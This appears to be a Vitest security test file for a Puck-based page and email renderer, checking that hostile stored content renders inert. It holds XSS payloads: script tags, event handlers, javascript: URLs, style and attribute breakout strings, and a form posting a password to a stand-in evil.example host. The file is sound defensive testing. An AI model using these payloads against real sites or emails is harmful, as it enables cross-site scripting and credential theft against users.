/**
 * Stored page data is untrusted: anyone who may save a page can store any
 * string in it, bypassing the editor. These tests render hostile page data
 * through the real renderers and check that nothing executable reaches the
 * HTML (GHSA-p58h-gw58-8m93).
 */

import { createElement, type ReactNode } from 'react'
import { renderToStaticMarkup, renderToString } from 'react-dom/server'
import type { Config, Data } from '@puckeditor/core'
import { describe, expect, it } from 'vitest'

import { PageRenderer } from '../../src/render/PageRenderer.js'
import { EmailRenderer } from '../../src/email/EmailRenderer.js'
import { renderToEmailHtml } from '../../src/email/renderToEmailHtml.js'
import { tiptapHtmlToEmailHtml, vmlBackgroundOpen } from '../../src/components/email/utils.js'
import { getEmailDocumentParts } from '../../src/email/email-document.js'

const page = (content: unknown[], rootProps: Record<string, unknown> = {}): Data =>
  ({ root: { props: rootProps }, content, zones: {} }) as unknown as Data

const block = (type: string, props: Record<string, unknown>, id = `${type}-1`) => ({ type, props: { id, ...props } })

const HOSTILE = [
  '<script>window.__XSS_FIRED = 1</script>',
  '<img src="x" onerror="window.__XSS_FIRED = 1">',
  '<iframe srcdoc="&lt;script&gt;parent.__XSS_FIRED = 1&lt;/script&gt;"></iframe>',
  '<a href="javascript:window.__XSS_FIRED = 1">click</a>',
  '<svg onload="window.__XSS_FIRED = 1"><script>window.__XSS_FIRED = 1</script></svg>',
  '<style>body { display: none }</style>',
  '<form action="https://evil.example/steal"><input name="password"><button formaction="javascript:1">go</button></form>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/">',
  '<p style="background:url(https://evil.example/track)" onclick="window.__XSS_FIRED = 1">styled</p>',
  '<math><mtext><table><mglyph><style><img src=x onerror="window.__XSS_FIRED = 1">',
].join('')

/** Nothing in `html` can run script, load a frame, or submit a form. */
function expectInert(document: string) {
  // A full email document has its own <head> (with <meta> and <style>): check from <body> on
  const html = document.includes('<body') ? document.slice(document.indexOf('<body')) : document
  expect(document).not.toMatch(/<script/i)
  expect(html).not.toMatch(/<script/i)
  expect(html).not.toMatch(/<iframe/i)
  expect(html).not.toMatch(/<(object|embed|svg|math|meta|base|form|button)\b/i)
  // React adds its own <link rel="preload" as="image"> for an <img>; nothing else may
  expect(html.replace(/<link rel="preload" as="image" href="[^"]*"\/>/g, '')).not.toMatch(/<link\b/i)
  expect(html).not.toMatch(/<style[^>]*>\s*body/i)
  expect(html).not.toMatch(/<[^>]*\son\w+\s*=/i)
  // A javascript: URL in an attribute. React swaps one for a `javascript:throw`
  // stub, which is inert; anything else is live.
  expect(html.replace(/javascript:throw new Error\([^"]*\)/g, '')).not.toMatch(/=\s*["']?\s*javascript:/i)
  expect(html).not.toMatch(/evil\.example/)
}

describe('RichText on a published page', () => {
  const html = (content: string) =>
    renderToStaticMarkup(createElement(PageRenderer, { data: page([block('RichText', { content })]) }))

  it('renders nothing executable from hostile stored HTML', () => {
    const out = html(HOSTILE)
    expectInert(out)
    expect(out).toContain('click')
    expect(out).toContain('styled')
  })

  it('keeps the formatting the editor produces', () => {
    const out = html(
      '<h2 style="text-align: center">Title</h2>' +
        '<p>Some <strong>bold</strong>, <em>italic</em>, <u>underlined</u>, <s>struck</s> and <code>code</code>.</p>' +
        '<p><span style="color: rgba(255, 0, 0, 0.5); font-size: 1.25rem">colored</span> <mark data-color="#ffff00" style="background-color: #ffff00; color: inherit">marked</mark> x<sup>2</sup> H<sub>2</sub>O</p>' +
        '<ul><li><p>one</p></li></ul><ol start="3"><li><p>three</p></li></ol>' +
        '<blockquote><p>quote</p></blockquote><pre><code class="language-ts">const a = 1 &lt; 2</code></pre><hr>' +
        '<p><a target="_blank" rel="noopener noreferrer nofollow" href="https://example.com/a?b=1&amp;c=2">link</a><br>next</p>',
    )
    expect(out).toContain('<h2 style="text-align:center">Title</h2>')
    expect(out).toContain('<strong>bold</strong>, <em>italic</em>, <u>underlined</u>, <s>struck</s> and <code>code</code>.')
    expect(out).toContain('<span style="color:rgba(255, 0, 0, 0.5);font-size:1.25rem">colored</span>')
    expect(out).toContain('<mark data-color="#ffff00" style="background-color:#ffff00;color:inherit">marked</mark>')
    expect(out).toContain('x<sup>2</sup> H<sub>2</sub>O')
    expect(out).toContain('<ul><li><p>one</p></li></ul><ol start="3"><li><p>three</p></li></ol>')
    expect(out).toContain('<blockquote><p>quote</p></blockquote><pre><code class="language-ts">const a = 1 &lt; 2</code></pre><hr/>')
    expect(out).toContain('<a target="_blank" rel="noopener noreferrer nofollow" href="https://example.com/a?b=1&amp;c=2">link</a><br/>next')
  })
})

describe('a block that takes its element name from a stored prop', () => {
  it.each(['script', 'style', 'title', 'iframe', 'svg'])('Heading never renders as <%s>', (level) => {
    const out = renderToStaticMarkup(
      createElement(PageRenderer, { data: page([block('Heading', { level, text: 'window.__XSS_FIRED = 1; body{--evil-marker:1}' })]) }),
    )
    expect(out).toMatch(/<h2 [^>]*>window\.__XSS_FIRED = 1; body\{--evil-marker:1\}<\/h2>/)
    expect(out).not.toMatch(new RegExp(`<${level}\\b`, 'i'))
  })

  it('Heading keeps its real levels', () => {
    const out = renderToStaticMarkup(createElement(PageRenderer, { data: page([block('Heading', { level: 'h4', text: 'Hi' })]) }))
    expect(out).toMatch(/<h4 [^>]*>Hi<\/h4>/)
  })

  it.each(['Section', 'Container', 'Flex', 'Grid'])('%s only renders as a layout element', (type) => {
    const html = (semanticElement: string) =>
      renderToStaticMarkup(createElement(PageRenderer, { data: page([block(type, { content: [], semanticElement })]) }))
    for (const tag of ['script', 'iframe', 'object', 'form', 'textarea']) expect(html(tag)).not.toMatch(new RegExp(`<${tag}\\b`, 'i'))
  })
})

describe('a Puck richtext field in any config', () => {
  // Puck renders a richtext field's stored string itself, before the block's
  // render runs, and its Suspense fallback writes that string as raw HTML.
  const config = {
    components: {
      Note: {
        fields: {
          body: { type: 'richtext' },
          items: { type: 'array', arrayFields: { text: { type: 'richtext' } } },
          box: { type: 'object', objectFields: { text: { type: 'richtext' } } },
          content: { type: 'slot' },
        },
        render: ({ body, items, box, content: Content }: {
          body: ReactNode
          items?: { text: ReactNode }[]
          box?: { text: ReactNode }
          content: () => ReactNode
        }) => createElement('article', null, body, items?.map((item, i) => createElement('div', { key: i }, item.text)), box?.text, createElement(Content)),
      },
    },
  } as unknown as Config

  const data = page([
    block('Note', {
      body: HOSTILE,
      items: [{ text: HOSTILE }],
      box: { text: HOSTILE },
      content: [block('Note', { body: HOSTILE, content: [] }, 'Note-2')],
    }),
  ])

  it('is sanitized by PageRenderer, at every depth', () => {
    const out = renderToString(createElement(PageRenderer, { data, config }))
    expectInert(out)
    expect(out.match(/styled/g)).toHaveLength(4)
  })

  it('a stored value that is not rich text (an array Puck would join and write as HTML) is dropped', () => {
    const smuggled = page([
      block('Note', { body: [HOSTILE], items: [{ text: [HOSTILE] }], box: { text: { toString: HOSTILE } }, content: [block('Note', { body: 7, content: [] }, 'Note-2')] }),
    ])
    for (const render of [renderToString, renderToStaticMarkup]) {
      const out = render(createElement(PageRenderer, { data: smuggled, config }))
      expectInert(out)
      expect(out).not.toContain('styled')
    }
  })

  it('is sanitized by EmailRenderer and renderToEmailHtml', () => {
    expectInert(renderToString(createElement(EmailRenderer, { data, config })))
    expectInert(renderToEmailHtml(data, { config }))
  })
})

describe('email', () => {
  it('EmailText renders nothing executable from hostile stored HTML', () => {
    const out = renderToEmailHtml(page([block('EmailText', { content: HOSTILE })]))
    expectInert(out)
    expect(out).toContain('styled')
  })

  it('EmailText keeps editor formatting and still inlines email styles', () => {
    const out = renderToEmailHtml(
      page([block('EmailText', { content: '<p>Hi <strong>there</strong> <a href="https://example.com">link</a></p><ul><li>one</li></ul>' })]),
    )
    expect(out).toMatch(/<p style="[^"]*margin-bottom:1em">Hi <strong>there<\/strong> <a style="color:#007bff;text-decoration:underline" href="https:\/\/example\.com">link<\/a><\/p>/)
    expect(out).toMatch(/<ul style="[^"]*"><li style="margin-bottom:0\.25em">one<\/li><\/ul>/)
  })

  it('EmailText text and attribute values that look like attributes are left alone', () => {
    // Dropping style="…" and class="…" by pattern used to pair a quote in one
    // attribute with a quote in the next and turn its value into attributes
    const content =
      '<span title="x style=">T"</span><span title=" onmouseover=alert(1) ">hover</span>' +
      '<span title="y class=">T"</span><span title=" onfocus=alert(1) ">focus</span>' +
      '<p>say style="x" and class="y" and &lt;p&gt; and &lt;a href&gt;</p>'
    const out = renderToEmailHtml(page([block('EmailText', { content })]))
    expect(out).toContain('<span title="x style=">T"</span><span title=" onmouseover=alert(1) ">hover</span>')
    expect(out).toContain('<span title="y class=">T"</span><span title=" onfocus=alert(1) ">focus</span>')
    expect(out).toMatch(/<p style="[^"]*">say style="x" and class="y" and &lt;p&gt; and &lt;a href&gt;<\/p>/)
    // The same output, as attributes: none named on*
    for (const tag of out.slice(out.indexOf('<body')).match(/<[a-z][^>]*>/gi) ?? []) {
      const withoutValues = tag.replace(/"[^"]*"/g, '""')
      expect(withoutValues).not.toMatch(/\son\w+/i)
    }
  })

  it('style props cannot break out of the style attribute', () => {
    const breakout = '16px"><img src=x onerror="window.__XSS_FIRED = 1"><p x="'
    const out = renderToEmailHtml(
      page([block('EmailText', { content: '<p>hello</p>', fontSize: breakout, lineHeight: breakout })]),
    )
    expectInert(out)
    expect(tiptapHtmlToEmailHtml('<p>hello</p>', { fontSize: breakout, color: breakout, lineHeight: breakout, fontFamily: breakout }))
      .not.toMatch(/<img/)
    expect(tiptapHtmlToEmailHtml('<p>hello</p>', { fontSize: '18px', color: '#112233', fontFamily: "'Times New Roman', Times, serif" }))
      .toContain(`<p style="font-size:18px;color:#112233;line-height:1.5;font-family:'Times New Roman', Times, serif;margin:0;padding:0;margin-bottom:1em">hello</p>`)
  })

  it('a wrapper background image cannot break out of the Outlook markup', () => {
    const src = 'https://example.com/a.png" /><![endif]--><script>window.__XSS_FIRED = 1</script><!--[if mso]><v:fill src="'
    expectInert(renderToEmailHtml(page([block('EmailWrapper', { content: [], backgroundImage: src })])))
    expect(vmlBackgroundOpen({ width: 600, src })).not.toMatch(/<script|<!\[endif\]-->\s*<script/)
    expect(vmlBackgroundOpen({ width: 600, src: 'https://example.com/a.png?x=1&y=2' }))
      .toContain('<v:fill type="frame" src="https://example.com/a.png?x=1&amp;y=2" />')
    expect(vmlBackgroundOpen({ width: '600px;"><script>' as unknown as number, src: 'https://example.com/a.png' })).not.toMatch(/<script/)
  })

  it('document settings cannot break out of the email shell', () => {
    const breakout = '"></div></body><script>window.__XSS_FIRED = 1</script><div x="'
    const out = renderToEmailHtml(
      page([], { previewText: `Hello & welcome${breakout}`, backgroundColor: breakout, fontFamily: breakout, maxWidth: breakout }),
    )
    expectInert(out)
    expect(out).toContain('Hello &amp; welcome')
    const { before } = getEmailDocumentParts({ previewText: breakout, backgroundColor: breakout, fontFamily: breakout, maxWidth: breakout as unknown as number })
    expect(before).not.toMatch(/<script/)
    expect(getEmailDocumentParts({ backgroundColor: '#fafafa', fontFamily: "Georgia, 'Times New Roman', serif", maxWidth: 640 }).before)
      .toContain(`<body style="margin:0;padding:0;background-color:#fafafa;font-family:Georgia, 'Times New Roman', serif;">`)
  })
})

describe('stored values in generated <style> tags', () => {
  it('cannot close the style element or write rules of their own', () => {
    const breakout = '10px} body{--evil-marker:1} </style><script>window.__XSS_FIRED = 1</script><style> .x{'
    const responsive = { xs: { top: 1, right: 1, bottom: 1, left: 1, unit: breakout, linked: true }, md: { top: 2, right: 2, bottom: 2, left: 2, unit: breakout, linked: true } }
    const dimensions = { xs: { mode: 'custom', maxWidth: { value: 1, unit: breakout, enabled: true } }, md: { mode: 'custom', maxWidth: { value: 2, unit: breakout, enabled: true } } }
    const out = renderToStaticMarkup(
      createElement(PageRenderer, {
        data: page(
          ['Section', 'Container', 'Flex', 'Grid', 'Columns', 'Spacer'].map((type) =>
            block(type, { content: [], padding: responsive, margin: responsive, customPadding: responsive, sectionPadding: responsive, dimensions, contentDimensions: dimensions }),
          ),
        ),
      }),
    )
    expect(out).toContain('<style>')
    expect(out).not.toMatch(/<script/i)
    expect(out).not.toContain('evil-marker')
  })
})
